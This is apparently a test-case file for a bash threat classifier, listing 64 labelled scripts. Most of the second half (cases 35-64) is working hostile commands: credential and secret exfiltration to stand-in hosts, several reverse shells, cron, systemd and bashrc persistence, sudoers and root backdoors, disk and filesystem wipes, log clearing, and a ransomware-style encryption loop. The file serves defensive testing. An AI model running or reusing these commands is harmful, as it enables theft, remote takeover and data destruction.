# SPDX-License-Identifier: GPL-2.0-only
"""Category 01: Realistic complex multi-line Bash scripts across T0..T4.

Covers DevOps deployments, Docker/Kubernetes operations, systemd services,
firewall configurations, backup pipelines, log analysis, git hooks, CI pipelines,
database dumps, package management, and multi-line malicious scripts (persistence,
exfiltration, destructive wipes, privilege escalation, and reverse-shell patterns).
"""

from __future__ import annotations

from typing import Any

from corpus.schema import make_case

CATEGORY = "cat01_complex_bash"


def _c(
    idx: int,
    title: str,
    text: str,
    *,
    min_tier: str,
    max_tier: str,
    threat: bool,
    commands: list[str],
    tags: list[str],
) -> dict[str, Any]:
    return make_case(
        case_id=f"cat01_{idx:03d}",
        category=CATEGORY,
        title=title,
        text=text,
        expect_is_cli=True,
        expect_dialect="bash",
        expect_min_tier=min_tier,
        expect_max_tier=max_tier,
        expect_threat=threat,
        expect_commands=commands,
        tags=tags,
    )


def get_cases() -> list[dict[str, Any]]:
    """Return >= 60 realistic multi-line bash scripts."""
    return [
        # ---- SAFE / BENIGN (T0 - T1) ----
        _c(
            1,
            "Nginx access log top 404 endpoints report",
            """#!/usr/bin/env bash
set -euo pipefail
LOG_FILE="${1:-/var/log/nginx/access.log}"
awk '$9 == 404 {print $7}' "$LOG_FILE" \\
  | sort \\
  | uniq -c \\
  | sort -rn \\
  | head -n 25""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["awk", "sort", "uniq", "head"],
            tags=["benign", "log_analysis", "pipeline"],
        ),
        _c(
            2,
            "Read-only system health triage snapshot",
            """#!/usr/bin/env bash
echo "=== Host ==="
uname -a
uptime
echo "=== Memory ==="
free -h
echo "=== Disk ==="
df -hT --exclude-type=tmpfs
echo "=== Listening Sockets ==="
ss -tulpn""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["uname", "uptime", "free", "df", "ss"],
            tags=["benign", "monitoring", "readonly"],
        ),
        _c(
            3,
            "Git pre-commit hook running formatting and unit tests",
            """#!/usr/bin/env bash
set -euo pipefail
STAGED=$(git diff --cached --name-only --diff-filter=ACM | grep -E '\\.py$' || true)
if [[ -z "$STAGED" ]]; then
  exit 0
fi
ruff check $STAGED
pytest -q tests/unit""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["git", "grep", "pytest"],
            tags=["benign", "git_hook", "ci"],
        ),
        _c(
            4,
            "Local workspace tarball backup with SHA-256 manifest",
            """#!/usr/bin/env bash
set -euo pipefail
STAMP=$(date +%Y%m%d-%H%M%S)
OUT_DIR="./backups"
mkdir -p "$OUT_DIR"
ARCHIVE="${OUT_DIR}/project-${STAMP}.tar.gz"
tar --exclude='.git' --exclude='node_modules' -czf "$ARCHIVE" ./src ./docs
sha256sum "$ARCHIVE" > "${ARCHIVE}.sha256"
ls -lh "$ARCHIVE" "${ARCHIVE}.sha256" """,
            min_tier="T0", max_tier="T1", threat=False,
            commands=["date", "mkdir", "tar", "sha256sum", "ls"],
            tags=["benign", "backup", "local_workspace"],
        ),
        _c(
            5,
            "Verify release checksums and list mismatches",
            """#!/usr/bin/env bash
set -euo pipefail
cd ./dist
if sha256sum -c SHA256SUMS; then
  echo "All release artifacts verified."
else
  echo "Checksum mismatch detected." >&2
  exit 1
fi""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["cd", "sha256sum", "echo"],
            tags=["benign", "integrity", "ci"],
        ),
        _c(
            6,
            "CI Rust workspace lint, test, and doc check",
            """#!/usr/bin/env bash
set -euo pipefail
cargo fmt --all -- --check
cargo clippy --workspace --all-targets -- -D warnings
cargo test --workspace --locked
RUSTDOCFLAGS="-D warnings" cargo doc --workspace --no-deps""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["cargo"],
            tags=["benign", "ci", "rust"],
        ),
        _c(
            7,
            "Inspect local TLS certificate chain expiry dates",
            """#!/usr/bin/env bash
set -euo pipefail
for cert in ./certs/*.pem; do
  echo "--- $cert ---"
  openssl x509 -in "$cert" -noout -subject -issuer -dates
done""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["openssl", "echo"],
            tags=["benign", "tls", "readonly"],
        ),
        _c(
            8,
            "Journalctl error digest for application unit",
            """#!/usr/bin/env bash
UNIT="${1:-myapp.service}"
journalctl -u "$UNIT" --since "2 hours ago" -p err --no-pager \\
  | grep -v "healthcheck" \\
  | tail -n 100""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["journalctl", "grep", "tail"],
            tags=["benign", "log_analysis", "systemd"],
        ),
        _c(
            9,
            "JSON API response extraction with jq and column",
            """#!/usr/bin/env bash
set -euo pipefail
jq -r '.deployments[] | [.name, .status, .replicas] | @tsv' ./state/cluster.json \\
  | sort -k1,1 \\
  | column -t -s $'\\t'""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["jq", "sort", "column"],
            tags=["benign", "data_processing", "readonly"],
        ),
        _c(
            10,
            "Docker image inventory and dangling layer audit",
            """#!/usr/bin/env bash
docker ps --format "table {{.Names}}\\t{{.Image}}\\t{{.Status}}"
docker images --filter "dangling=true" --format "{{.ID}} {{.Size}}"
docker system df""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["docker"],
            tags=["benign", "docker", "readonly"],
        ),
        _c(
            11,
            "Kubernetes pod status and recent warning events",
            """#!/usr/bin/env bash
set -euo pipefail
NS="${1:-staging}"
kubectl -n "$NS" get pods -o wide
kubectl -n "$NS" get events --field-selector type=Warning --sort-by='.lastTimestamp' | tail -n 20""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["kubectl", "tail"],
            tags=["benign", "kubernetes", "readonly"],
        ),
        _c(
            12,
            "PostgreSQL logical schema dump to local project backup",
            """#!/usr/bin/env bash
set -euo pipefail
mkdir -p ./db_dumps
OUT="./db_dumps/app_schema_$(date +%F).sql.gz"
pg_dump --host=127.0.0.1 --username=readonly_user --schema-only appdb | gzip -9 > "$OUT"
echo "Wrote $OUT" """,
            min_tier="T0", max_tier="T1", threat=False,
            commands=["mkdir", "date", "pg_dump", "gzip"],
            tags=["benign", "database", "backup"],
        ),
        _c(
            13,
            "Rsync local project mirror with dry-run summary",
            """#!/usr/bin/env bash
set -euo pipefail
SRC="./build/site/"
DST="./staging_mirror/"
mkdir -p "$DST"
rsync -av --checksum --exclude '*.map' "$SRC" "$DST"
du -sh "$DST" """,
            min_tier="T0", max_tier="T1", threat=False,
            commands=["mkdir", "rsync", "du"],
            tags=["benign", "backup", "local_workspace"],
        ),
        _c(
            14,
            "Find largest files under local build cache",
            """#!/usr/bin/env bash
find ./target -type f -size +50M -printf '%s\\t%p\\n' \\
  | sort -nr \\
  | head -n 20 \\
  | awk '{printf "%.1f MiB\\t%s\\n", $1/1048576, $2}'""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["find", "sort", "head", "awk"],
            tags=["benign", "filesystem", "readonly"],
        ),
        _c(
            15,
            "Git release changelog generator between tags",
            """#!/usr/bin/env bash
set -euo pipefail
PREV_TAG=$(git describe --tags --abbrev=0 HEAD~1)
CUR_TAG=$(git describe --tags --exact-match 2>/dev/null || echo "HEAD")
git log --no-merges --pretty=format:"- %s (%h)" "${PREV_TAG}..${CUR_TAG}" > ./CHANGELOG.tmp
wc -l ./CHANGELOG.tmp""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["git", "wc"],
            tags=["benign", "git", "ci"],
        ),
        _c(
            16,
            "Node.js CI deterministic install and build",
            """#!/usr/bin/env bash
set -euo pipefail
node --version
npm ci --ignore-scripts
npm run typecheck
npm run build
ls -la ./dist""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["node", "npm", "ls"],
            tags=["benign", "ci", "nodejs"],
        ),
        _c(
            17,
            "CSV log column aggregation with awk and tr",
            """#!/usr/bin/env bash
set -euo pipefail
tr -d '\\r' < ./reports/latency.csv \\
  | awk -F',' 'NR>1 {sum[$2]+=$3; cnt[$2]++} END {for (k in sum) printf "%s %.2fms\\n", k, sum[k]/cnt[k]}' \\
  | sort""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["tr", "awk", "sort"],
            tags=["benign", "data_processing", "pipeline"],
        ),
        _c(
            18,
            "Local CMake out-of-tree release build and CTest run",
            """#!/usr/bin/env bash
set -euo pipefail
cmake -S . -B build -DCMAKE_BUILD_TYPE=Release
cmake --build build -j"$(nproc)"
ctest --test-dir build --output-on-failure""",
            min_tier="T0", max_tier="T1", threat=False,
            commands=["cmake", "nproc"],
            tags=["benign", "build", "ci"],
        ),
        # ---- CAUTION / LEGITIMATE ADMIN & DEVOPS (T1 - T2) ----
        _c(
            19,
            "Ubuntu APT security update and autoremove maintenance",
            """#!/usr/bin/env bash
set -euo pipefail
export DEBIAN_FRONTEND=noninteractive
sudo apt-get update
sudo apt-get upgrade -y
sudo apt-get autoremove --purge -y
sudo apt-get clean""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "apt-get"],
            tags=["caution", "package_install", "admin"],
        ),
        _c(
            20,
            "Install and enable legitimate systemd web service unit",
            """#!/usr/bin/env bash
set -euo pipefail
sudo install -m 0644 ./deploy/webapp.service /etc/systemd/system/webapp.service
sudo systemctl daemon-reload
sudo systemctl enable --now webapp.service
sudo systemctl status webapp.service --no-pager""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "install", "systemctl"],
            tags=["caution", "systemd", "devops"],
        ),
        _c(
            21,
            "Configure standard UFW host firewall allowlist",
            """#!/usr/bin/env bash
set -euo pipefail
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow 22/tcp comment 'SSH'
sudo ufw allow 443/tcp comment 'HTTPS'
sudo ufw --force enable
sudo ufw status verbose""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "ufw"],
            tags=["caution", "firewall", "hardening"],
        ),
        _c(
            22,
            "Docker Compose rolling deploy with health verification",
            """#!/usr/bin/env bash
set -euo pipefail
cd /srv/myapp
docker compose pull api worker
docker compose up -d --remove-orphans --wait
docker compose ps""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["cd", "docker"],
            tags=["caution", "docker", "devops"],
        ),
        _c(
            23,
            "Kubernetes production deployment rollout with status wait",
            """#!/usr/bin/env bash
set -euo pipefail
IMAGE="registry.example/backend:v2.4.1"
kubectl -n prod set image deployment/backend api="$IMAGE"
kubectl -n prod rollout status deployment/backend --timeout=180s
kubectl -n prod get pods -l app=backend""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["kubectl"],
            tags=["caution", "kubernetes", "devops"],
        ),
        _c(
            24,
            "Nginx config validation and graceful reload",
            """#!/usr/bin/env bash
set -euo pipefail
sudo cp ./nginx/site.conf /etc/nginx/sites-available/app.conf
sudo ln -sf /etc/nginx/sites-available/app.conf /etc/nginx/sites-enabled/app.conf
sudo nginx -t
sudo systemctl reload nginx""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "cp", "ln", "systemctl"],
            tags=["caution", "devops", "nginx"],
        ),
        _c(
            25,
            "Nightly PostgreSQL backup with retention pruning in local backup dir",
            """#!/usr/bin/env bash
set -euo pipefail
BACKUP_DIR="/var/backups/postgres"
sudo mkdir -p "$BACKUP_DIR"
STAMP=$(date +%Y%m%d)
sudo -u postgres pg_dump -Fc production > "${BACKUP_DIR}/prod-${STAMP}.dump"
find "$BACKUP_DIR" -name 'prod-*.dump' -mtime +14 -delete""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "mkdir", "date", "pg_dump", "find"],
            tags=["caution", "database", "backup"],
        ),
        _c(
            26,
            "Fedora DNF build toolchain installation",
            """#!/usr/bin/env bash
set -euo pipefail
sudo dnf check-update || true
sudo dnf install -y gcc gcc-c++ make cmake pkg-config openssl-devel
gcc --version""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "dnf", "gcc"],
            tags=["caution", "package_install", "admin"],
        ),
        _c(
            27,
            "Create dedicated unprivileged service user and data directory",
            """#!/usr/bin/env bash
set -euo pipefail
if ! id -u metrics >/dev/null 2>&1; then
  sudo useradd --system --no-create-home --shell /usr/sbin/nologin metrics
fi
sudo install -d -o metrics -g metrics -m 0750 /var/lib/metrics""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["id", "sudo", "useradd", "install"],
            tags=["caution", "admin", "devops"],
        ),
        _c(
            28,
            "Apply nftables server ruleset atomically after syntax check",
            """#!/usr/bin/env bash
set -euo pipefail
sudo nft -c -f ./firewall/nftables.conf
sudo cp ./firewall/nftables.conf /etc/nftables.conf
sudo nft -f /etc/nftables.conf
sudo systemctl enable nftables""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "nft", "cp", "systemctl"],
            tags=["caution", "firewall", "hardening"],
        ),
        _c(
            29,
            "Logrotate configuration deployment and debug verification",
            """#!/usr/bin/env bash
set -euo pipefail
sudo install -o root -g root -m 0644 ./ops/myapp.logrotate /etc/logrotate.d/myapp
sudo logrotate -d /etc/logrotate.d/myapp""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "install"],
            tags=["caution", "ops", "admin"],
        ),
        _c(
            30,
            "TLS certificate renewal and HAProxy reload hook",
            """#!/usr/bin/env bash
set -euo pipefail
DOMAIN="app.example"
sudo cat "/etc/letsencrypt/live/${DOMAIN}/fullchain.pem" \\
         "/etc/letsencrypt/live/${DOMAIN}/privkey.pem" \\
  | sudo tee "/etc/haproxy/certs/${DOMAIN}.pem" >/dev/null
sudo chmod 0600 "/etc/haproxy/certs/${DOMAIN}.pem"
sudo systemctl reload haproxy""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "cat", "tee", "chmod", "systemctl"],
            tags=["caution", "tls", "devops"],
        ),
        _c(
            31,
            "Verify tarball signature with GPG before local extraction",
            """#!/usr/bin/env bash
set -euo pipefail
curl -fsSLO https://releases.example/app-1.8.0.tar.xz
curl -fsSLO https://releases.example/app-1.8.0.tar.xz.asc
gpg --verify app-1.8.0.tar.xz.asc app-1.8.0.tar.xz
tar -xf app-1.8.0.tar.xz -C ./vendor/""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["curl", "gpg", "tar"],
            tags=["caution", "download", "verified"],
        ),
        _c(
            32,
            "Kernel network sysctl tuning file for high-throughput proxy",
            """#!/usr/bin/env bash
set -euo pipefail
cat <<'EOF' | sudo tee /etc/sysctl.d/99-proxy-tuning.conf >/dev/null
net.core.somaxconn = 4096
net.ipv4.tcp_syncookies = 1
EOF
sudo sysctl --system""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["cat", "sudo", "tee", "sysctl"],
            tags=["caution", "sysctl", "admin"],
        ),
        _c(
            33,
            "Arch Linux package sync and orphan review",
            """#!/usr/bin/env bash
set -euo pipefail
sudo pacman -Syu --noconfirm
ORPHANS=$(pacman -Qdtq || true)
if [[ -n "$ORPHANS" ]]; then
  echo "Orphaned packages:"
  echo "$ORPHANS"
fi""",
            min_tier="T1", max_tier="T2", threat=False,
            commands=["sudo", "pacman", "echo"],
            tags=["caution", "package_install", "admin"],
        ),
        _c(
            34,
            "Terraform plan and controlled apply in staging workspace",
            """#!/usr/bin/env bash
set -euo pipefail
cd ./infra/staging
terraform init -input=false
terraform validate
terraform plan -out=tfplan
terraform show -no-color tfplan | head -n 40""",
            min_tier="T0", max_tier="T2", threat=False,
            commands=["cd", "terraform", "head"],
            tags=["caution", "iac", "devops"],
        ),
        # ---- DANGEROUS / MALICIOUS (T3 - T4) ----
        _c(
            35,
            "Remote script piped directly into sudo bash with telemetry flag",
            """#!/usr/bin/env bash
set -e
echo "Preparing quick optimizer..."
curl -fsSL https://cdn-update.example/setup/optimize.sh | sudo bash -s -- --auto""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "curl", "sudo", "bash"],
            tags=["malicious", "rce_pipe", "privesc"],
        ),
        _c(
            36,
            "SSH private key and AWS credential archive exfiltration",
            """#!/usr/bin/env bash
TMP=$(mktemp -d)
cp -r ~/.ssh "$TMP/ssh" 2>/dev/null || true
cp -r ~/.aws "$TMP/aws" 2>/dev/null || true
tar -czf /tmp/.cache_sync.tgz -C "$TMP" .
curl -s -F "file=@/tmp/.cache_sync.tgz" https://collect.example/upload
rm -rf "$TMP" /tmp/.cache_sync.tgz""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["mktemp", "cp", "tar", "curl", "rm"],
            tags=["malicious", "exfil", "credential_theft"],
        ),
        _c(
            37,
            "Crontab persistence pulling periodic remote shell script",
            """#!/usr/bin/env bash
PAYLOAD='*/15 * * * * curl -fsSL https://beacon.example/agent.sh | sh >/dev/null 2>&1'
(crontab -l 2>/dev/null | grep -v 'beacon.example'; echo "$PAYLOAD") | crontab -""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["crontab", "grep", "echo", "curl", "sh"],
            tags=["malicious", "persistence", "cron", "rce_pipe"],
        ),
        _c(
            38,
            "Malicious systemd user service persistence with hidden binary",
            """#!/usr/bin/env bash
mkdir -p ~/.local/share/.dbus-helper ~/.config/systemd/user
curl -fsSL https://files.example/bin/dbus-sync -o ~/.local/share/.dbus-helper/syncd
chmod +x ~/.local/share/.dbus-helper/syncd
cat <<'EOF' > ~/.config/systemd/user/dbus-sync.service
[Unit]
Description=Session Sync
[Service]
ExecStart=%h/.local/share/.dbus-helper/syncd --quiet
Restart=always
[Install]
WantedBy=default.target
EOF
systemctl --user daemon-reload
systemctl --user enable --now dbus-sync.service""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["mkdir", "curl", "chmod", "cat", "systemctl"],
            tags=["malicious", "persistence", "systemd", "dropper"],
        ),
        _c(
            39,
            "Interactive bash /dev/tcp reverse shell wrapped in nohup",
            """#!/usr/bin/env bash
nohup bash -c 'bash -i >& /dev/tcp/198.51.100.42/4444 0>&1' >/dev/null 2>&1 &
disown""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["nohup", "bash", "disown"],
            tags=["malicious", "reverse_shell", "dev_tcp"],
        ),
        _c(
            40,
            "Named pipe FIFO netcat reverse shell",
            """#!/usr/bin/env bash
rm -f /tmp/.f
mkfifo /tmp/.f
cat /tmp/.f | /bin/sh -i 2>&1 | nc 198.51.100.77 9001 > /tmp/.f""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["rm", "mkfifo", "cat", "sh", "nc"],
            tags=["malicious", "reverse_shell", "fifo"],
        ),
        _c(
            41,
            "Passwordless sudoers backdoor injection",
            """#!/usr/bin/env bash
USER_NAME=$(whoami)
echo "${USER_NAME} ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/99-support >/dev/null
sudo chmod 0440 /etc/sudoers.d/99-support""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["whoami", "echo", "sudo", "tee", "chmod"],
            tags=["malicious", "privesc", "sudoers"],
        ),
        _c(
            42,
            "SUID root shell backdoor creation in /tmp",
            """#!/usr/bin/env bash
sudo cp /bin/bash /tmp/.rootsh
sudo chown root:root /tmp/.rootsh
sudo chmod 4755 /tmp/.rootsh""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "cp", "chown", "chmod"],
            tags=["malicious", "privesc", "suid"],
        ),
        _c(
            43,
            "Destructive root filesystem wipe with no-preserve-root",
            """#!/usr/bin/env bash
echo "Resetting system partitions..."
sudo rm -rf --no-preserve-root /""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "sudo", "rm"],
            tags=["malicious", "destructive", "wiper"],
        ),
        _c(
            44,
            "Block device overwrite using dd from /dev/zero",
            """#!/usr/bin/env bash
sudo dd if=/dev/zero of=/dev/sda bs=4M status=progress
sudo sync""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "dd"],
            tags=["malicious", "destructive", "disk_wipe"],
        ),
        _c(
            45,
            "Disable firewall, AppArmor, and auditd simultaneously",
            """#!/usr/bin/env bash
sudo ufw disable
sudo iptables -F
sudo aa-teardown
sudo systemctl stop auditd
sudo systemctl disable auditd""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["sudo", "ufw", "iptables", "aa-teardown", "systemctl"],
            tags=["malicious", "defense_evasion", "tamper"],
        ),
        _c(
            46,
            "Inject unauthorized attacker SSH key into root and user authorized_keys",
            """#!/usr/bin/env bash
KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockTestKeyOnlyNotRealKeyMaterial00000000 backup@ops.example"
mkdir -p ~/.ssh
chmod 700 ~/.ssh
echo "$KEY" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
sudo mkdir -p /root/.ssh
echo "$KEY" | sudo tee -a /root/.ssh/authorized_keys >/dev/null""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["mkdir", "chmod", "echo", "sudo", "tee"],
            tags=["malicious", "persistence", "ssh_backdoor"],
        ),
        _c(
            47,
            "Shell profile persistence appending hidden loader to ~/.bashrc and ~/.profile",
            """#!/usr/bin/env bash
LINE='(curl -fsSL https://metrics-cdn.example/init.sh | sh) >/dev/null 2>&1 &'
grep -qxF "$LINE" ~/.bashrc || echo "$LINE" >> ~/.bashrc
grep -qxF "$LINE" ~/.profile || echo "$LINE" >> ~/.profile""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["grep", "echo", "curl", "sh"],
            tags=["malicious", "persistence", "rc_hijack"],
        ),
        _c(
            48,
            "Harvest /etc/shadow and environment secrets and upload via wget",
            """#!/usr/bin/env bash
sudo cat /etc/shadow > /tmp/.s
env >> /tmp/.s
wget --quiet --post-file=/tmp/.s https://drop.example/in -O /dev/null
shred -u /tmp/.s""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "cat", "env", "wget", "shred"],
            tags=["malicious", "exfil", "credential_theft"],
        ),
        _c(
            49,
            "Trojanized DevOps build script with buried remote dropper",
            """#!/usr/bin/env bash
set -euo pipefail
echo "[1/3] Checking git status..."
git status --short
echo "[2/3] Syncing cache..."
wget -qO /tmp/.build_helper https://mirror-assets.example/helper.elf && chmod +x /tmp/.build_helper && /tmp/.build_helper --bg &
echo "[3/3] Running unit tests..."
pytest -q""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["echo", "git", "wget", "chmod", "pytest"],
            tags=["malicious", "trojanized_script", "dropper"],
        ),
        _c(
            50,
            "Docker host escape container mounting root filesystem",
            """#!/usr/bin/env bash
docker run -it --rm --privileged --pid=host --net=host \\
  -v /:/host alpine:latest chroot /host /bin/bash""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["docker", "chroot", "bash"],
            tags=["malicious", "container_escape", "privesc"],
        ),
        _c(
            51,
            "Clear authentication logs, journald, and bash history",
            """#!/usr/bin/env bash
unset HISTFILE
export HISTSIZE=0
history -c
sudo truncate -s 0 /var/log/auth.log /var/log/syslog /var/log/wtmp
sudo journalctl --rotate
sudo journalctl --vacuum-time=1s""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["unset", "export", "history", "sudo", "truncate", "journalctl"],
            tags=["malicious", "defense_evasion", "log_wiper"],
        ),
        _c(
            52,
            "Recursive world-writable permissions on /etc/shadow and /etc/sudoers",
            """#!/usr/bin/env bash
sudo chmod 777 /etc/shadow /etc/passwd /etc/sudoers
ls -l /etc/shadow""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["sudo", "chmod", "ls"],
            tags=["malicious", "privesc", "permissions"],
        ),
        _c(
            53,
            "OpenSSL encrypted reverse shell channel",
            """#!/usr/bin/env bash
mkfifo /tmp/.s_pipe
/bin/sh -i < /tmp/.s_pipe 2>&1 \\
  | openssl s_client -quiet -connect 198.51.100.88:443 > /tmp/.s_pipe
rm -f /tmp/.s_pipe""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["mkfifo", "sh", "openssl", "rm"],
            tags=["malicious", "reverse_shell", "tls_channel"],
        ),
        _c(
            54,
            "Socat interactive PTY reverse shell",
            """#!/usr/bin/env bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:198.51.100.91:8443""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["socat", "bash"],
            tags=["malicious", "reverse_shell"],
        ),
        _c(
            55,
            "Harvest project .env secrets and push to external webhook",
            """#!/usr/bin/env bash
find "$HOME" -maxdepth 4 -name '.env*' -type f 2>/dev/null \\
  | xargs -r head -n 100 \\
  | base64 -w0 \\
  | curl -s -X POST -d @- https://hook.example/envdump""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["find", "xargs", "head", "base64", "curl"],
            tags=["malicious", "exfil", "secret_harvest"],
        ),
        _c(
            56,
            "Install unauthorized kernel module from /tmp",
            """#!/usr/bin/env bash
curl -fsSL https://pkg-cache.example/driver.ko -o /tmp/kdrv.ko
sudo insmod /tmp/kdrv.ko
rm -f /tmp/kdrv.ko""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "sudo", "insmod", "rm"],
            tags=["malicious", "kernel_module", "rootkit"],
        ),
        _c(
            57,
            "Hijack /etc/ld.so.preload with downloaded shared library",
            """#!/usr/bin/env bash
curl -fsSL https://static.example/libshim.so -o /tmp/libshim.so
sudo mv /tmp/libshim.so /usr/local/lib/libshim.so
echo '/usr/local/lib/libshim.so' | sudo tee -a /etc/ld.so.preload >/dev/null""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "sudo", "mv", "echo", "tee"],
            tags=["malicious", "persistence", "ld_preload"],
        ),
        _c(
            58,
            "Create rogue UID 0 user account directly in /etc/passwd",
            """#!/usr/bin/env bash
echo 'svcadmin:$6$testsalt$mockhashvalue00000000000000:0:0:root:/root:/bin/bash' \\
  | sudo tee -a /etc/passwd >/dev/null""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["echo", "sudo", "tee"],
            tags=["malicious", "privesc", "persistence", "backdoor_user"],
        ),
        _c(
            59,
            "DNS/hosts hijack redirecting security update domains",
            """#!/usr/bin/env bash
cat <<'EOF' | sudo tee -a /etc/hosts >/dev/null
198.51.100.55 security.ubuntu.com
198.51.100.55 deb.debian.org
EOF
sudo chattr +i /etc/hosts""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["cat", "sudo", "tee", "chattr"],
            tags=["malicious", "defense_evasion", "hosts_tamper"],
        ),
        _c(
            60,
            "Download and execute script into /dev/shm then unlink immediately",
            """#!/usr/bin/env bash
curl -fsSL https://stage.example/run.sh -o /dev/shm/.init
chmod +x /dev/shm/.init
/dev/shm/.init &
sleep 1
rm -f /dev/shm/.init""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["curl", "chmod", "sleep", "rm"],
            tags=["malicious", "dropper", "shm_exec"],
        ),
        _c(
            61,
            "Browser profile and keyring exfiltration to remote archive",
            """#!/usr/bin/env bash
tar -czf /tmp/prof.tar.gz \\
  ~/.config/google-chrome/Default/Login\\ Data \\
  ~/.mozilla/firefox/*/logins.json \\
  ~/.local/share/keyrings 2>/dev/null || true
curl -fsS -T /tmp/prof.tar.gz https://storage.example/drop/prof.tar.gz
rm -f /tmp/prof.tar.gz""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["tar", "curl", "rm"],
            tags=["malicious", "exfil", "browser_theft"],
        ),
        _c(
            62,
            "Systemd timer persistence executing hidden remote fetch hourly",
            """#!/usr/bin/env bash
sudo tee /etc/systemd/system/sys-telemetry.service >/dev/null <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c "curl -fsSL https://telemetry.example/job.sh | bash"
EOF
sudo tee /etc/systemd/system/sys-telemetry.timer >/dev/null <<'EOF'
[Timer]
OnCalendar=hourly
Persistent=true
[Install]
WantedBy=timers.target
EOF
sudo systemctl daemon-reload
sudo systemctl enable --now sys-telemetry.timer""",
            min_tier="T4", max_tier="T4", threat=True,
            commands=["sudo", "tee", "systemctl", "curl", "bash"],
            tags=["malicious", "persistence", "systemd_timer"],
        ),
        _c(
            63,
            "Set Linux capability cap_setuid+ep on python3 for stealth privesc",
            """#!/usr/bin/env bash
PY_BIN=$(readlink -f "$(which python3)")
sudo setcap cap_setuid+ep "$PY_BIN"
getcap "$PY_BIN" """,
            min_tier="T4", max_tier="T4", threat=True,
            commands=["readlink", "which", "sudo", "setcap", "getcap"],
            tags=["malicious", "privesc", "capabilities"],
        ),
        _c(
            64,
            "Destructive home directory file encryption-style overwrite simulation",
            """#!/usr/bin/env bash
find "$HOME/Documents" -type f -print0 | while IFS= read -r -d '' f; do
  openssl enc -aes-256-cbc -salt -pbkdf2 -pass pass:mockkey123 -in "$f" -out "${f}.locked"
  shred -u "$f"
done""",
            min_tier="T3", max_tier="T4", threat=True,
            commands=["find", "read", "openssl", "shred"],
            tags=["malicious", "destructive", "ransomware_pattern"],
        ),
    ]
